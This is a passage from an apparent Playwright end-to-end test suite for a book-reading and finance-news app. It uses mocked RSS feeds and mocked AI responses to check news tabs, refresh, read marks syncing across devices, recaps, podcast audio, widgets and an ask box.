  const NAMES = { gold: 'Gold', silver: 'Silver', crude: 'Crude oil', natgas: 'Natural gas', copper: 'Copper' }, tails = ['prices climb as buyers return', 'futures slip on a stronger dollar', 'demand outlook lifts traders', 'supply worries shake the market', 'inventory report surprises analysts', 'exports reach a record this quarter'];
  const feeds = await a.evaluate(() => [...new Set(Object.values(__news.COMMODITIES).flatMap((c) => c.feeds.map((f) => f.u)))]);
  const commFeed = (v) => { const items = Object.entries(NAMES).flatMap(([k, n]) => tails.map((t, i) => ({ t: `${n} ${t} ${v} ${k}${i}`, u: `https://www.livemint.com/commodity/${v}-${k}-${i}`, d: `A story about the ${n.toLowerCase()} market and what moves it this week.`, p: nowStr }))); items.push({ t: 'Gold rate today in Delhi, Mumbai and Chennai for jewellery buyers', u: 'https://www.livemint.com/commodity/city', d: 'gold gold', p: nowStr }, { t: 'Sugar mills ask for a higher support price this season', u: 'https://www.livemint.com/commodity/sugar', d: 'Cane.', p: nowStr }); for (const u of feeds) PAGES.set(u, { type: 'application/xml', body: mkRss(items) }); };
  commFeed('one');
  await a.waitForFunction(() => /Recall · 2 of/.test(document.querySelector('#sheet').innerText)); await a.evaluate(() => { for (let i = 0; i < 6 && __back(); i++); }); // the next card is drawn a moment after Got it
  const titles = (p) => p.locator('#news .nw-card h3').allTextContents(), tabTo = async (p, k) => { await p.click(`#news [data-tab=${k}]`); await p.waitForSelector(`#news [data-tab=${k}].on`); await p.waitForSelector('#news .nw-sec .nw-card'); };
  await a.click('#libNews'); await a.waitForSelector('#news .nw-card');
  const seen = {};
  for (const [k, n] of Object.entries(NAMES)) {
    await tabTo(a, k);
    const i = await a.evaluate(() => ({ secs: [...document.querySelectorAll('#news .nw-sec h2')].map((x) => x.firstChild.textContent), n: document.querySelectorAll('#news .nw-card').length, audio: !!document.querySelector('#news .nw-audio'), wide: document.querySelector('#news').shadowRoot.querySelector('.scroll').scrollWidth > innerWidth + 1, small: [...document.querySelectorAll('#news .nw-tabs button, #news .nw-refresh')].filter((b) => b.offsetHeight < 44 || b.offsetWidth < 44).length }));
    seen[k] = await titles(a);
    check(`${n} tab shows one Top 5 on its own subject, no India/Global split`, i.n === 5 && i.secs.join() === 'Top 5' && !i.audio && !i.wide && !i.small && seen[k].every((t) => t.startsWith(n + ' ')), JSON.stringify([i, seen[k]]));
  }
  await tabTo(a, 'gold');
  await a.locator('#news .nw-card').first().click();
  await a.waitForSelector('#news .nw-body p:not(.nw-status)');
  const before = aiSent.length;
  await a.locator('#news .nw-actions button', { hasText: 'Simplify to the core' }).click();
  await a.waitForSelector('#news .nw-bulb-box li');
  await a.fill('#news .nw-form input', 'What does this mean for gold?'); await a.click('#news .nw-form button'); await a.waitForSelector('#news .nw-turn .nw-a strong');
  check('a commodity story opens in full with the Bulb and Ask Gemini', aiSent.slice(before).map((x) => x.mode).join() === 'news,newsask' && aiSent[before].text.includes('Monetary Policy Committee') && aiSent[before].chapter === 'Gold', JSON.stringify(aiSent.slice(before).map((x) => [x.mode, x.chapter])));
  await a.evaluate(() => __back()); await a.waitForSelector('#news [data-tab=gold].on');

  // 13. Refresh fetches the latest, on a commodity tab and on Finance
  const atOf = (p, k) => p.evaluate((k) => { const e = __news.readCache(); return k === 'finance' ? e.at : e.tabs[k].at; }, k), refresh = async (p, k) => { const was = await atOf(p, k); await p.click('#news .nw-refresh'); await p.waitForFunction(([k, was]) => { const e = __news.readCache(); return (k === 'finance' ? e.at : e.tabs[k].at) > was && !document.querySelector('#news .nw-refresh').disabled; }, [k, was]); };
  commFeed('two'); await refresh(a, 'gold');
  const goldTwo = await titles(a);
  check('Refresh on a commodity tab shows the latest stories and the time', goldTwo.length === 5 && goldTwo.every((t) => / two gold/.test(t)) && /Updated \d/.test(await a.locator('#news .nw-fresh').innerText()), JSON.stringify(goldTwo));
  await tabTo(a, 'finance');
  PAGES.set('https://search.cnbc.com/rs/search/combinedcms/view.xml?partnerId=wrss01&id=10000664', { type: 'application/xml', body: mkRss([{ t: 'Federal Reserve minutes show a split over the next rate cut', u: 'https://www.cnbc.com/2026/12/30/fed-minutes.html', d: 'Treasury yields and the dollar moved after the Federal Reserve minutes.', p: new Date().toUTCString() }, glob1[2]]) });
  await refresh(a, 'finance');
  const finA = await titles(a);
  check('Refresh on Finance shows the latest India and Global stories', finA.length === 10 && finA.some((t) => /minutes show a split/.test(t)) && /Updated \d/.test(await a.locator('#news .nw-fresh').innerText()), JSON.stringify(finA));

  // 14. Two devices: the same stories and the same read / unread marks
  const idAt = (p, i) => p.evaluate((i) => { const t = document.querySelectorAll('#news .nw-card h3')[i].textContent, e = __news.readCache(); return [...e.india, ...e.global, ...Object.values(e.tabs).flatMap((x) => x.items)].find((x) => x.title === t).id; }, i);
  await tabTo(a, 'gold');
  const readId = await idAt(a, 1), unreadId = await idAt(a, 2);
  for (const i of [1, 2]) { await a.locator('#news .nw-card').nth(i).click(); await a.waitForSelector('#news .nw-body p:not(.nw-status)'); if (i === 2) { await a.locator('#news .nw-actions button', { hasText: 'Mark unread' }).click(); await a.waitForSelector('#news .nw-actions button >> text=Mark read'); } await a.evaluate(() => __back()); }
  const marks = (p) => p.evaluate(() => [...document.querySelectorAll('#news .nw-card')].map((c) => c.classList.contains('seen') ? 1 : 0).join(''));
  const marksA = await marks(a);
  check('opening marks a story read and Mark unread takes it back', marksA === '01000', marksA);
  await sync(a);
  const b = await device('News-tablet', { width: 800, height: 1000 });
  await sync(b);
  const rss = () => webLog.filter((u) => /rss|feed|news\.google/i.test(u)).length, n0 = rss();
  await b.click('#libNews'); await b.waitForSelector('#news .nw-card');
  const finB = await titles(b);
  await tabTo(b, 'gold');
  check('the second device shows exactly the same Finance and Gold stories without fetching', JSON.stringify(finB) === JSON.stringify(finA) && JSON.stringify(await titles(b)) === JSON.stringify(goldTwo) && rss() === n0, JSON.stringify({ finB, fetched: rss() - n0 }));
  check('and the same read and unread marks', await marks(b) === marksA && await b.evaluate(([r, u]) => __news.isRead(r) && !__news.isRead(u), [readId, unreadId]), await marks(b));
  // a change arriving while the screen is open appears on it, same tab
  await a.locator('#news .nw-card').nth(3).click(); await a.waitForSelector('#news .nw-body p:not(.nw-status)'); await a.evaluate(() => __back()); await sync(a); await sync(b);
  await b.waitForFunction(() => document.querySelectorAll('#news .nw-card.seen').length === 2);
  check('a mark from the other device appears on the open screen', await b.locator('#news [data-tab=gold].on').count() === 1);
  // each tab is merged on its own: one device refreshes Finance, the other Gold, before either has synced
  commFeed('three'); await refresh(b, 'gold'); const goldThree = await titles(b);
  await tabTo(a, 'finance'); PAGES.set('https://search.cnbc.com/rs/search/combinedcms/view.xml?partnerId=wrss01&id=10000664', { type: 'application/xml', body: mkRss([{ t: 'Federal Reserve chair speaks on inflation and bank rules', u: 'https://www.cnbc.com/2026/12/30/fed-chair.html', d: 'The Federal Reserve chair spoke on inflation, yields and banks.', p: new Date().toUTCString() }, glob1[2]]) });
  await refresh(a, 'finance'); const finThree = await titles(a);
  await sync(a); await sync(b); await sync(a);
  await tabTo(a, 'gold'); const gA = await titles(a); await tabTo(a, 'finance'); const fA = await titles(a);
  const gB = await titles(b); await tabTo(b, 'finance'); const fB = await titles(b);
  check('a Finance refresh and a Gold refresh on two devices both survive and reach both', [gA, gB].every((x) => JSON.stringify(x) === JSON.stringify(goldThree)) && [fA, fB].every((x) => JSON.stringify(x) === JSON.stringify(finThree)), JSON.stringify([gA, gB, goldThree]));
  await a.evaluate(() => { while (window.__newsBack?.()) ; });
},
async v149() {
  const a = await device('V149', { width: 1005, height: 600 });
  const aiSent = [];
  await a.context().route('https://nightstand-ai.pages.dev/**', async (r) => {
    const q = r.request(), h = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' };
    if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers: h });
    if (q.url().endsWith('/api/session')) return r.fulfill({ status: 200, headers: h, contentType: 'application/json', body: '{"s":"v149-s"}' });
    const b = JSON.parse(q.postData() || '{}'); aiSent.push(b);
    const ans = b.mode === 'table'
      ? '## What this table shows\nRevenue rose from 100 to 125 (+25% YoY) while EBITDA margin held at 20%.'
      : b.mode === 'recap'
        ? '## The story so far\nUp to page 2, we established compounding and cash flow discipline with zero spoilers.'
        : b.mode === 'map'
          ? '## Core thesis\nA clear roadmap covering valuation [p. 1] and risk management [p. 2].'
          : 'Plain answer grounded in this page about EBITDA and margins.';
    return r.fulfill({ status: 200, headers: { ...h, 'content-type': 'text/event-stream' }, body: `data: ${JSON.stringify({ t: ans })}\n\ndata: {"done":true,"left":19}\n\n` });
  });
  await a.evaluate(() => { localStorage.setItem('ns-ai-ok', '1'); localStorage.setItem('ns-ai-sess', JSON.stringify({ s: 'v149-s', at: Date.now() })); });

  // 1. Seed active + finished books: Finished shelf sits at the very bottom with gold ribbon, active shelves exclude finished books
  await a.evaluate(async () => {
    const { S } = __ns, now = Date.now();
    const body1 = 'Page 1 discusses EBITDA, CAGR, and RBI repo rate policy in Indian corporate finance. Revenue 2025: 100 crore, 2026: 125 crore, EBITDA margin 20%. '.repeat(14) + '\n\n' + 'SPOILER_TEXT_NEVER_SEND Page 2 explains SEBI margin rules and free cash flow valuation in clear detail. '.repeat(14);
    const body2 = 'Philosophy reflections on stoicism, ethics, and meaning in everyday life. '.repeat(24);
    await S.putFile('v1', new Blob([body1], { type: 'text/plain' }));
    await S.putFile('v2', new Blob([body2], { type: 'text/plain' }));
    await S.save0('books', 'v1', { title: 'Indian Finance Deep Dive', author: 'A. Analyst', shelf: 'Finance', pages: 120, size: body1.length, added: now, opened: now - 7 * 864e5, pct: 0.65, pos: { p: 1, o: 1200 }, done: false, drive: { off: 'text', title: 'v1.txt' } }, true);
    await S.save0('books', 'v2', { title: 'Finished Stoic Classic', author: 'M. Aurelius', shelf: 'Philosophy', pages: 210, size: body2.length, added: now - 1000, opened: now - 2000, pct: 1, done: true, doneAt: now, pos: { p: 1, o: 0 }, drive: { off: 'text', title: 'v2.txt' } }, true);
    __ns.covCtx().library(true);
  });
  await a.waitForTimeout(250);
  const shelfCheck = await a.evaluate(() => {
    const heads = [...document.querySelectorAll('#grid h2')].map((x) => x.innerText);
    const doneEl = document.querySelector('#grid .bk[data-bid="v2"]');
    return { heads, hasDoneClass: !!doneEl?.classList.contains('done-book'), lastHead: heads.at(-1) || '' };
  });
  check('Finished shelf sits at the bottom with finished books separated from active shelves',
    shelfCheck.lastHead.startsWith('Finished') && !shelfCheck.heads.some((x) => x.startsWith('Philosophy')) && shelfCheck.hasDoneClass,
    JSON.stringify(shelfCheck));

  // 2. Shelf remains completely steady (no tilt/shake physics or cat overlay)
  check('bookshelf stays steady with tilt/shake physics removed', await a.evaluate(() => !window.__shelf && !document.querySelector('#grid .ns-cat') && document.querySelectorAll('#grid.shelf .cv[data-lean]').length === 0));

  // 3. Smooth hardcover open + resume page-riffle + recap offer + smooth close with 0 leftover .book-morph
  await a.locator('#grid .bk[data-bid="v1"] .open').click();
  await a.waitForSelector('.book-morph', { timeout: 1000 }).catch(() => {});
  await a.waitForFunction(() => !document.querySelector('#rd').hidden && document.querySelectorAll('.book-morph').length === 0, null, { timeout: 4000 });
  const recapToast = await a.locator('#toast').innerText().catch(() => '');
  check('reopening a book idle 5+ days offers Where was I recap and cleans up open animation', /Where was I/i.test(recapToast), recapToast);

  // 4. Finance Lens toggle ON underlines finance terms & tapping shows instant offline popup
  await a.evaluate(async () => { const L = await __ns.getLens(); L.setLensOn(true); L.applyLens(document.querySelector('#flow')); });
  const lensCount = await a.locator('#flow .ns-lens-term').count();
  await a.locator('#flow .ns-lens-term').first().click();
  await a.waitForSelector('#def:not([hidden])');
  const lensPop = await a.locator('#def').innerText();
  check('Finance Lens underlines finance terms and opens instant offline popup on tap', lensCount > 0 && lensPop.length > 10 && aiSent.length === 0, `count=${lensCount} pop=${lensPop.slice(0, 80)}`);
  await a.evaluate(async () => { const L = await __ns.getLens(); L.setLensOn(false); L.applyLens(document.querySelector('#flow')); document.querySelector('#def').hidden = true; });

  // 5. Tablet landscape Split-Screen Notes & Ask Gemini panel beside the book
  await a.evaluate(() => __ns.toggleSplit('notes'));
  await a.waitForSelector('#splitPane:not([hidden])');
  await a.fill('#splitPane textarea', 'Margin note on #valuation');
  await a.locator('#splitPane button', { hasText: /Save|Add/i }).first().click();
  await a.waitForFunction(() => __ns.S.marksOf('v1').some((m) => /#valuation/.test(m.n || '')));
  await a.locator('#splitPane button', { hasText: 'Ask Gemini' }).click();
  await a.fill('#splitPane input', 'Explain EBITDA');
  await a.locator('#splitPane button[type="submit"]').click();
  await a.waitForFunction(() => (document.querySelector('#splitPane')?.innerText || '').includes('Plain answer grounded'));
  check('split-screen panel saves inline notes and streams Gemini beside the book', true);
  await a.evaluate(() => __back()); // closes split pane first

  // 6. Table/Chart Tap-to-Explain, Spoiler-free Recap, and Book in 5 Minutes Map
  await a.evaluate(() => __ns.openTableAi());
  await a.waitForFunction(() => (document.querySelector('#sheet')?.innerText || '').includes('+25% YoY'));
  check('Table & Chart Tap-to-Explain streams mode=table breakdown', aiSent.some((x) => x.mode === 'table'));
  await a.evaluate(() => __back());

  await a.evaluate(() => __ns.openRecap());
  await a.waitForFunction(() => (document.querySelector('#sheet')?.innerText || '').includes('zero spoilers'));
  const recapReq = aiSent.find((x) => x.mode === 'recap');
  check('Catch-Me-Up Recap streams mode=recap strictly up to current page with zero spoilers', !!recapReq && !recapReq.text.includes('SPOILER_TEXT_NEVER_SEND'));
  await a.evaluate(() => __back());

  await a.evaluate(() => __ns.openBookMap('v1'));
  await a.waitForFunction(() => (document.querySelector('#sheet')?.innerText || '').includes('Core thesis'));
  check('Book in 5 Minutes Map streams mode=map with clickable roadmap', aiSent.some((x) => x.mode === 'map'));
  await a.evaluate(() => __back());

  // 7. Auto-Audio Podcast Player bar starts, skips, stops cleanly on stopListen/setMode('page') even with Android silent hush, and closes on Back
  await a.evaluate(() => {
    window.__podSpoken = [];
    window.__awakeLog = [];
    const origAwake = window.Native.awake.bind(window.Native);
    window.Native.awake = (on) => { window.__awakeLog.push(!!on); return origAwake(on); };
    window.Native.speak = (id, t) => { window.__podSpoken.push(t); }; // never resolves on its own, like a long sentence on Android
    window.Native.hush = () => {}; // Android tts.stop() sends no __spoke callback
  });
  await a.evaluate(() => __ns.togglePodcast());
  await a.waitForSelector('#podcastBar:not([hidden])');
  await a.waitForFunction(() => (window.__podSpoken || []).length >= 1, null, { timeout: 4000 });
  check('Podcast Audio bar opens, speaks sentences, and keeps screen awake', await a.evaluate(async () => {
    const pod = await __ns.ensurePod();
    return !document.querySelector('#podcastBar').hidden && pod.isActive() && window.__awakeLog.at(-1) === true;
  }));
  await a.evaluate(() => __ns.stopListen());
  await a.waitForTimeout(80);
  const stopPodRes = await a.evaluate(async () => {
    const pod = await __ns.ensurePod();
    return { active: pod.isActive(), playing: pod.isPlaying(), speak: !!__ns.R.speak, hidden: document.querySelector('#podcastBar').hidden, awake: window.__awakeLog.at(-1) };
  });
  check('stopListen() cleanly stops Podcast mode and releases awake even when Native.hush sends no callback',
    !stopPodRes.active && !stopPodRes.playing && !stopPodRes.speak && stopPodRes.hidden && stopPodRes.awake === false,
    JSON.stringify(stopPodRes));

  // Restart podcast and verify Back also stops it, then close book
  await a.evaluate(() => __ns.togglePodcast());
  await a.waitForSelector('#podcastBar:not([hidden])');
  await a.evaluate(() => __back()); // stops podcast
  await a.evaluate(() => __back()); // closes book with smooth closeBookAnim
  await a.waitForTimeout(500);
  check('smooth book close returns to library with 0 leftover morph layers', await a.evaluate(() => !document.querySelector('#lib').hidden && document.querySelectorAll('.book-morph').length === 0));

  // 8. Cross-Book Concept Notebook & Custom Bookshelf Collections
  await a.evaluate(async () => {
    await __ns.S.save('marks', 'hl-c2', { t: 'hl', book: 'v2', p: 1, o: 0, p2: 1, o2: 20, q: 'Cash flow and valuation discipline', n: 'Links to #valuation', c: 'y', at: Date.now() });
  });
  await a.evaluate(() => __ns.openConcepts());
  await a.waitForSelector('#sheet button');
  const conText = await a.locator('#sheet').innerText();
  check('Cross-Book Concept Notebook clusters notes across books', /valuation/i.test(conText), conText.slice(0, 200));
  await a.evaluate(() => __back());

  await a.evaluate(async () => {
    const id = await __ns.Col.createCollection('Trading Desk', 3, () => {});
    await __ns.Col.toggleBookInCollection(id, 'v1', () => {});
    __ns.covCtx().library(true);
  });
  await a.locator('#shelves button', { hasText: 'Trading Desk' }).click();
  check('Custom Bookshelf Collection filters library cleanly', await a.locator('#grid .bk').count() === 1);
  await a.locator('#shelves button', { hasText: 'Trading Desk' }).click();

  // 9. Finance News Event Radar + Finance Course Interactive Scenario Quiz
  PAGES.set('re:livemint|economictimes|business-standard|cnbc|rbi|yahoo|reuters', {
    body: `<?xml version="1.0"?><rss version="2.0"><channel><item><title>RBI keeps repo rate steady at 6.5% on inflation comfort</title><link>https://www.livemint.com/markets/rbi-ev</link><description>RBI held repo rate steady.</description><pubDate>${new Date().toUTCString()}</pubDate></item></channel></rss>`,
  });
  await a.click('#libNews');
  await a.waitForSelector('#news .nw-events summary');
  await a.locator('#news .nw-events summary').click();
  const evText = await a.locator('#news .nw-events').innerText();
  check('Finance News Event Radar shows upcoming macro/expiry events', evText.length > 40, evText.slice(0, 160));
  await a.evaluate(() => { while (window.__newsBack?.()) ; });

  await a.click('#libLearn');
  await a.waitForFunction(() => !!window.__learn?.openLesson);
  await a.evaluate(() => window.__learn.openLesson('ac1'));
  await a.waitForSelector('#learn .ln-quiz button.ln-qz-go');
  await a.locator('#learn .ln-quiz button.ln-qz-go').click();
  await a.waitForSelector('#learn .ln-quiz .ln-qz-q');
  const qBtns = await a.locator('#learn .ln-quiz button').count();
  check('Finance Course lesson renders interactive 3-scenario module quiz', qBtns >= 3, String(qBtns));
  await a.evaluate(() => { while (window.__learnBack?.()) ; });

  // 10. Recursive Drive folder auto-sync + Universal Google Books fallback
  await a.evaluate(async () => {
    await __ns.S.save('marks', 'cfg-folders', { t: 'cfg', book: '-', folders: [{ uri: 'drive:finance', name: 'Finance', auto: true }] });
    const r = await __ns.autoSync();
    window.__autoRes = r;
  });
  const autoRes = await a.evaluate(() => ({ r: window.__autoRes, hasOne: [...__ns.S.books.values()].some((b) => /One/i.test(b.title)) }));
  check('watched Drive folder recursively auto-imports nested subfolder books', autoRes.hasOne, JSON.stringify(autoRes));

  // Verify setMode('page') on a real PDF stops Podcast mode cleanly even with silent Android hush
  await a.evaluate(async () => {
    const id = [...__ns.S.books.entries()].find(([, b]) => /One/i.test(b.title))?.[0];
    await __ns.openBook(id);
  });
  await a.waitForFunction(() => !document.querySelector('#rd').hidden && !!__ns.R.x?.pdf, null, { timeout: 8000 });
  await a.evaluate(() => { window.__podSpoken = []; __ns.togglePodcast(); });
  await a.waitForSelector('#podcastBar:not([hidden])');
  await a.waitForFunction(() => (window.__podSpoken || []).length >= 1, null, { timeout: 4000 });
  await a.evaluate(() => __ns.setMode('page'));
  await a.waitForTimeout(100);
  const pageStopRes = await a.evaluate(async () => {
    const pod = await __ns.ensurePod();
    return { active: pod.isActive(), speak: !!__ns.R.speak, awake: window.__awakeLog.at(-1), mode: __ns.R.mode };
  });
  check('switching to original page view stops Podcast mode and releases awake',
    pageStopRes.mode === 'page' && !pageStopRes.active && !pageStopRes.speak && pageStopRes.awake === false,
    JSON.stringify(pageStopRes));
  await a.evaluate(() => __back());

  PAGES.set('re:openlibrary\\.org/search\\.json', { body: JSON.stringify({ docs: [] }) });
  PAGES.set('re:googleapis\\.com/books/v1/volumes', { body: JSON.stringify({ items: [{ volumeInfo: { title: 'Obscure Quantum Compendium', authors: ['Dr. K. Rao'], categories: ['Science / Physics'], description: 'A treatise on quantum mechanics.' } }] }) });
  const gbRes = await a.evaluate(async () => {
    const { lookupOnline } = await import('./sorter.js');
    return lookupOnline({ title: 'Obscure Quantum Compendium', author: 'Dr. K. Rao' }, { id: 'gb-test', author: 'Dr. K. Rao', lookupOn: () => true });
  });
  check('Google Books universal fallback classifies books unknown to offline & Open Library', gbRes.status === 'ok' && gbRes.shelf === 'Science', JSON.stringify(gbRes));
},
async ask() { // one box for any question, the search over all books, and what the home screen widgets are given
  const a = await device('Ask', { width: 390, height: 844 }), sent = [], cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' };
  await a.context().route('https://nightstand-ai.pages.dev/**', async (r) => { const q = r.request(); if (q.method() !== 'POST') return r.fulfill({ status: 204, headers: cors }); const b = JSON.parse(q.postData()); sent.push(b); return r.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: `data: ${JSON.stringify({ t: b.mode === 'books' ? 'Cash and profit differ [1].' : 'Because blue light scatters most.' })}\n\ndata: {"done":true,"left":9}\n\n` }); });
  await a.evaluate(() => { localStorage.removeItem('ns-ai-ok'); localStorage.setItem('ns-ai-sess', JSON.stringify({ s: 'x', at: Date.now() })); });
  await open(a, 'One.pdf').catch(async () => {}); await a.evaluate(() => {}); if (!await a.evaluate(() => !!__ns.R.id)) { await a.evaluate(() => __back()); }
  await back(a);
  const tid = await a.evaluate(async () => { const f = new Blob(['# Cash\n\nWorking capital is the money a shop needs every day.\n\nProfit is not cash, said the merchant of Surat.'], { type: 'text/plain' }), id = 'askbook'; await __ns.S.putFile(id, f); await __ns.S.save0('books', id, { title: 'The Merchant', pages: 1, size: f.size, added: 5, opened: 9e12, pct: .4, kind: 'book', auto: 1 }); __ns.S.onchange(); return id; });
  await a.click('#askBox'); await a.waitForSelector('.ask-thread + p', { state: 'attached' }); await a.fill('#sheet input', 'Why is the sky blue?'); await a.press('#sheet input', 'Enter'); await a.waitForSelector('#sheet [role=status] button'); check('says that Gemini gets the question, before the first one', sent.length === 0 && await a.locator('#sheet button', { hasText: 'Allow' }).count() === 1);
  await a.locator('#sheet button', { hasText: 'Allow' }).click(); await a.waitForFunction(() => /scatters/.test(document.querySelector('.ask-a')?.textContent || ''));
  check('any question from the front page', sent[0].mode === 'newsask' && sent[0].question === 'Why is the sky blue?', JSON.stringify(sent[0]).slice(0, 200));
  await a.locator('#sheet button', { hasText: 'Only my books' }).click(); await a.fill('#sheet input', 'What did the merchant say about profit?'); await a.press('#sheet input', 'Enter'); await a.waitForSelector('.ask-src button');
  check('a question to all books sends the passages that fit, with book and page', sent[1].mode === 'books' && /\[1\] The Merchant, page 1: .*merchant of Surat/.test(sent[1].text), JSON.stringify(sent[1]).slice(0, 300));
  await a.locator('.ask-src button').first().click(); await shown(a); check('the source opens the book', await a.evaluate((id) => __ns.R.id === id, tid)); await back(a);
  await a.click('#askBox'); check('the talk is still there when the box is opened again', await a.locator('.ask-turn').count() === 2); await a.locator('#sheet button', { hasText: 'Only my books' }).click(); await a.fill('#sheet input', 'zebra quasar'); await a.press('#sheet input', 'Enter'); await a.waitForFunction(() => /Nothing about this/.test(document.querySelector('#sheet').textContent)); check('nothing found: Gemini is not asked', sent.length === 2);
  await a.evaluate(() => __back());
  const w = await a.evaluate(async () => { const got = { cov: [] }; window.Native = { widgetsOn: () => true, widgetCover: (id, b) => { if (b) got.cov.push(id); return !!b; }, widgets: (j) => { got.j = JSON.parse(j); } }; const M = await import('./widgets.js'); Object.assign(__ns.S.books.get('askbook'), { pct: .4, done: 0, opened: 9e12 }); __ns.Cloud.addPages('askbook', 1, new Date().toLocaleDateString('en-CA')); await M.push({ kindOf: __ns.kindOf, pctOf: (b) => Math.floor((b.pct || 0) * 100), categoryOf: __ns.categoryOf }); delete window.Native; return got; });
  check('widgets: books being read, pages and lessons are handed over', w.j?.read[0]?.t === 'The Merchant' && w.j.read[0].p === 40 && w.j.u === 'pages' && Object.values(w.j.days).some((x) => x >= 1) && w.j.learn.length === 8 && !!w.j.learn[0].t, JSON.stringify(w.j).slice(0, 400));
  await a.evaluate(() => __openAt('book:askbook')); await shown(a); check('widget tap: the book', await a.evaluate(() => __ns.R.id === 'askbook'));
  await a.evaluate(() => __openAt('stats')); await a.waitForSelector('#sheet .st-line'); check('widget tap: the numbers', await a.evaluate(() => !__ns.R.id));
  await a.evaluate((l) => __openAt('lesson:' + l), w.j.learn[0].id); await a.waitForFunction(() => window.__learnActive?.()); check('widget tap: a lesson', true); await a.evaluate(() => { __learn.close(); return __openAt('ask'); }); await a.waitForSelector('#sheet .ask-thread'); check('widget tap: the question box', true);
},
async quiet() { // what happens while nobody looks: briefing, big news, the daily backup; how a story came about; the next page in simple words
  const a = await device('Quiet', { width: 390, height: 844 }), cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' }, sent = []; await a.emulateMedia({ reducedMotion: 'reduce' });
  const item = (t, src, ago, l) => `<item><title>${t} - ${src}</title><link>https://news.google.com/rss/articles/${l}</link><pubDate>${new Date(Date.now() - ago * 36e5).toUTCString()}</pubDate></item>`, rss = (...l) => `<?xml version="1.0"?><rss><channel>${l.join('')}</channel></rss>`;
  PAGES.set('re:^https://news\\.google\\.com/rss/search.*Reliance.*when%3A1d', { type: 'text/xml', body: rss(item('Reliance shares crash after refinery fire halts output', 'Mint', 1, 'a'), item('Reliance shares crash as refinery fire halts output at Jamnagar', 'ET', 1.2, 'b'), item('Refinery fire halts output, Reliance shares crash', 'NDTV Profit', 1.5, 'c'), item('Reliance opens a small new shop in Pune today', 'Local', 1, 'd')) });
  PAGES.set('re:^https://news\\.google\\.com/rss/search.*when%3A30d', { type: 'text/xml', body: rss(item('Refinery fire at Reliance plant put out within hours', 'Mint', 30, 'e'), item('Reliance plans record refinery output this winter', 'ET', 200, 'f'), item('Weather stays cold in the northern plains again', 'IMD', 50, 'g')) });
  await a.context().route('https://nightstand-ai.pages.dev/**', async (r) => { const q = r.request(); if (q.method() !== 'POST') return r.fulfill({ status: 204, headers: cors }); const b = JSON.parse(q.postData()); sent.push(b); return r.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: `data: ${JSON.stringify({ t: b.mode === 'rewrite' ? b.text : 'This is the spoken briefing of the day. '.repeat(5) })}\n\ndata: ${JSON.stringify({ done: true, left: 50 })}\n\n` }); });
  const r = await a.evaluate(async () => {
    localStorage.setItem('ns-ai-ok', '1'); localStorage.setItem('ns-ai-sess', JSON.stringify({ s: 'x', at: Date.now() }));
    const N = await import('./news.js'), Q = await import('./quiet.js'), c = { S: __ns.S, lookupOn: () => true }, got = [], tell = (o) => got.push(o), noon = new Date().setHours(12, 0, 0, 0), six = new Date().setHours(5, 45, 0, 0);
    await __ns.More.setItem('watch', 'reliance', { name: 'Reliance' }); N.prime(c);
    const real = Date.now(), first = await Q.alerts(c, tell, noon), day = N.editionDay(six + 16 * 6e4), st = (i) => ({ id: 's' + i, region: 'india', source: 'Mint', title: 'Story number ' + i + ' about the market today', summary: 'Some words.', link: 'https://news.google.com/x' + i, at: real });
    localStorage.setItem('ns-told-at', String(real - 3 * 36e5)); const hits = Q.big(await N.search('"Reliance" when:1d'), 'Reliance', real - 5 * 36e5);
    localStorage.setItem('ns-told-at', '1'); const atNoon = Math.max(noon, 0), n1 = await Q.alerts(c, tell, atNoon), n2 = await Q.alerts(c, tell, atNoon + 6e4), night = await Q.alerts(c, tell, new Date().setHours(23, 0, 0, 0));
    localStorage.setItem('ns-news-v1', JSON.stringify({ day, at: real, india: [st(1), st(2)], global: [st(3)], tabs: {}, read: {} })); await Q.work(c, { morning: true, tell, now: six }); await Q.work(c, { morning: true, tell, now: six + 6e4 });
    const tomorrow = N.editionDay(real + 864e5), ed0 = JSON.parse(localStorage.getItem('ns-news-v1')), before = ed0.at; localStorage.setItem('ns-news-v1', JSON.stringify({ ...ed0, day: tomorrow })); const early = (await N.ensureEdition(real)).at === before && !(await N.checkMorning(real)); localStorage.setItem('ns-news-v1', JSON.stringify(ed0));
    return { early, first, hits: hits.map((h) => [h.n, h.x.title]), n1, n2, night, got, script: await N.briefScript(JSON.parse(localStorage.getItem('ns-news-v1'))), told: Q.told() };
  });
  check('big news: one line for what three papers bring, nothing for the small shop', r.hits.length === 1 && r.hits[0][0] === 3 && /crash/.test(r.hits[0][1]), JSON.stringify(r.hits)); check('a new list starts from now; nothing twice; quiet at night', r.first === 0 && r.n2 === 0 && r.night === 0 && r.got.filter((x) => x.kind === 'news').length === r.n1, JSON.stringify(r).slice(0, 500));
  const m = r.got.filter((x) => x.kind === 'morning'); check('the briefing is made once, before six, and announced once', m.length === 1 && m[0].open === 'brief' && sent.filter((x) => x.mode === 'brief').length === 1 && /spoken briefing/.test(r.script), sent.map((x) => x.mode).join() + JSON.stringify([m, r.script.slice(0, 60)]));
  check('the paper made at 5:45 is not thrown away before 6', r.early);
  // the way of a story
  await a.evaluate(() => { const st = { id: 'big1', region: 'global', source: 'Mint', title: 'Reliance refinery fire: shares crash as output halts', summary: '', link: 'https://news.google.com/z', at: Date.now(), told: Date.now(), name: 'Reliance' }; localStorage.setItem('ns-told', JSON.stringify([st])); return __openAt('news:big1'); });
  const news = a.locator('.nw-art'); await news.locator('button', { hasText: 'How it developed' }).click(); await a.locator('.nw-tl').waitFor(); const tl = await a.locator('.nw-tl li').allInnerTexts();
  check('a notification opens its story, and its past stands in order', tl.length >= 2 && /This story/.test(tl.at(-1)) && !tl.some((x) => /Weather/.test(x)), JSON.stringify(tl)); await shot(a, 'timeline');
  const was = sent.length; await a.locator('.nw-line .nw-chip').click(); for (let i = 0; i < 60 && sent.length === was; i++) await a.waitForTimeout(100); check('the dated headlines go along when it is told as one story', sent.length === was + 1 && /^- .*(Mint|ET)/.test(sent.at(-1).related[0]), JSON.stringify(sent.at(-1)).slice(0, 300)); await a.evaluate(() => __news.close());
  // the next page in simple words
